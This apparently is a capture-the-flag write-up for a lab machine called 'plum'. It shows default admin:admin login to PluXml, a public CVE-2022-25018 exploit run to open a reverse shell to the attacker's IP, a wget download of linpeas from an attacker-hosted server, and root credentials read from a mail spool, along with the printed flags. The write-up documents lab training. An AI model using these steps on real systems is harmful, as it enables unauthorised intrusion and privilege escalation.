# plum

## Initial access

Ran `autorecon` to enumerate the target:

```
sudo autorecon 192.168.139.28
```

Open ports discovered:

- **22** — SSH (OpenSSH 8.4p1 Debian 5+deb11u1 (protocol 2.0))
- **80** — HTTP (Apache httpd 2.4.56 ((Debian)))

Browsed to `http://192.168.139.28` — identified as **PluXml**, a blog/CMS platform. Found a link to the admin panel at `http://192.168.139.28/core/admin/`.

Logged in as `admin` at `http://192.168.139.28/core/admin/` using the common credentials `admin:admin`. The admin dashboard shows PluXml version 5.8.7.

Searched online for PluXml version 5.8.7 vulnerabilities — found that it is affected by **CVE-2022-25018**, an authenticated remote code execution vulnerability. A proof-of-concept exploit script was located at [erlaplante/pluxml-rce](https://github.com/erlaplante/pluxml-rce).

Ran the CVE-2022-25018 exploit script and caught a reverse shell using `penelope`:

```
python3 pluxml.py http://192.168.139.28 admin admin 192.168.45.208 4444
[+] Attempting login...
[+] Successfully logged in as: admin
[+] Attempting to modify template...
[+] Attemtping to save template...
[+] Check your listener...
```

Retrieved the `local.txt` flag:

```
www-data@plum:/var/www/html$ find / -name local.txt 2>/dev/null
/var/www/local.txt

www-data@plum:/var/www/html$ cat /var/www/local.txt
7584984bbab3ef9979e3013fb4ccb4a2
```

## Privilege escalation

Uploaded `linpeas.sh` to the target for privilege escalation enumeration. Set up a Python HTTP server on the attacker machine:

```
# Host
python3 -m http.server 9001

ip a
inet 192.168.45.208/24

# Target
www-data@plum:/var/www/html$ cd /tmp
www-data@plum:/tmp$ which wget
/usr/bin/wget

www-data@plum:/var/www/html$ wget http://192.168.45.208:9001/linux/enum/linpeas.sh
```

Ran `linpeas.sh` to enumerate privilege escalation vectors:

```
www-data@plum:/tmp$ chmod +x linpeas.sh
www-data@plum:/tmp$ ./linpeas.sh
```

Important findings from the output:

```
╔══════════╣ Active Ports (T1049)
══╣ Active Ports (netstat) (T1049)
tcp        0      0 0.0.0.0:22              0.0.0.0:*               LISTEN      -
tcp        0      0 127.0.0.1:25            0.0.0.0:*               LISTEN      -
tcp6       0      0 :::80                   :::*                    LISTEN      -
tcp6       0      0 :::22                   :::*                    LISTEN      -
tcp6       0      0 ::1:25                  :::*                    LISTEN      -
...
╔══════════╣ Mails (limit 50) (T1114.001)
   272394      8 -rw-rw----   1 www-data mail         4556 Dec  4 07:23 /var/mail/www-data
   272394      8 -rw-rw----   1 www-data mail         4556 Dec  4 07:23 /var/spool/mail/www-data
```

Read `/var/mail/www-data` — found an email from `root@localhost` with the subject "URGENT - DDOS ATTACK" containing root credentials:

```
From root@localhost Fri Aug 25 06:31:47 2023
Return-path: <root@localhost>
Envelope-to: www-data@localhost
Delivery-date: Fri, 25 Aug 2023 06:31:47 -0400
Received: from root by localhost with local (Exim 4.94.2)
	(envelope-from <root@localhost>)
	id 1qZU6V-0000El-Pw
	for www-data@localhost; Fri, 25 Aug 2023 06:31:47 -0400
To: www-data@localhost
From: root@localhost
Subject: URGENT - DDOS ATTACK"
Reply-to: root@localhost
Message-Id: <E1qZU6V-0000El-Pw@localhost>
Date: Fri, 25 Aug 2023 06:31:47 -0400

We are under attack. We've been targeted by an extremely complicated and sophisicated DDOS attack. I trust your skills. Please save us from this. Here are the credentials for the root user:
root:6s8kaZZNaZZYBMfh2YEW
Thanks,
Administrator
```

The email contains root credentials: `root:6s8kaZZNaZZYBMfh2YEW`. Used them to gain a root shell:

```
www-data@plum:/tmp$ su root
Password: 6s8kaZZNaZZYBMfh2YEW

root@plum:/tmp# whoami
root
```

Retrieved the `proof.txt` flag:

```
root@plum:/tmp# cd /root
root@plum:~# cat proof.txt
639ecc5e675b480fd848965700e229e5
```
